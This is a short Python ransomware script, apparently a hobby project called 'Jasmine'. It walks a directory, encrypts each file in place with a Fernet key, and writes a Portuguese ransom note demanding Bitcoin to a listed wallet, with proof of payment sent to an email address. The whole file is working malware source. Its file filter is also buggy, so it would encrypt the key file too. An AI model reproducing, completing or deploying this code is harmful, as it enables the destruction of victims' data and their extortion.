from cryptography.fernet import Fernet
import os

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def criptografar_dados(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "Jasmine.py" or not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def gerar_mensagem_resgate():
    with open("LEIA-ME AGORA.txt", "w") as f:
        f.write("=-=-=-=-=-=-=-=-=-=-=-= LGA1155dev passou por aqui =-=-=-=-=-=-=-=-=-=-=-= \n \n")
        f.write("                                                                          ")
        f.write("Seus arquivos foram criptografados!!!!")
        f.write("Caso queira recuperar esses arquivos de merda")
        f.write("Você precisa mandar 0.189 BTC para esse endereço:")
        f.write("                                                                          \n")
        f.write("Endereço: bc1qx4yh9nnjxf83qrsew2sjz0ft4cs6ykg552rzt4rughasn6mzrhwszwd0ps \n \n")
        f.write("nome da wallet: never_gonna_give_u_up_wallet \n")
        f.write("E deve enviar o comprovante de que realizou essa transferencia para esse email: \n")
        f.write("Email: LGA1155@proton.me \n")
        f.write("Caso opte por não transferir, todos os seus arquivos nunca mais poderão ser recuperados! \n")
        f.write("Pense bem em sua escolha... \n \n")
        f.write("=-=-=-=-=-=-=-=-=-=-=-= LGA1155dev passou por aqui =-=-=-=-=-=-=-=-=-=-=-=")
        
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_dados(arquivo, chave)
    gerar_mensagem_resgate()
    print("Jasmine never gonna give you up, never gonna let you down, never gonna run around and desert you, Jasmine never gonna make you cry, never gonna say GoodBye, never gonna tell a lie and hurt you...")

if __name__=="__main__":
    main()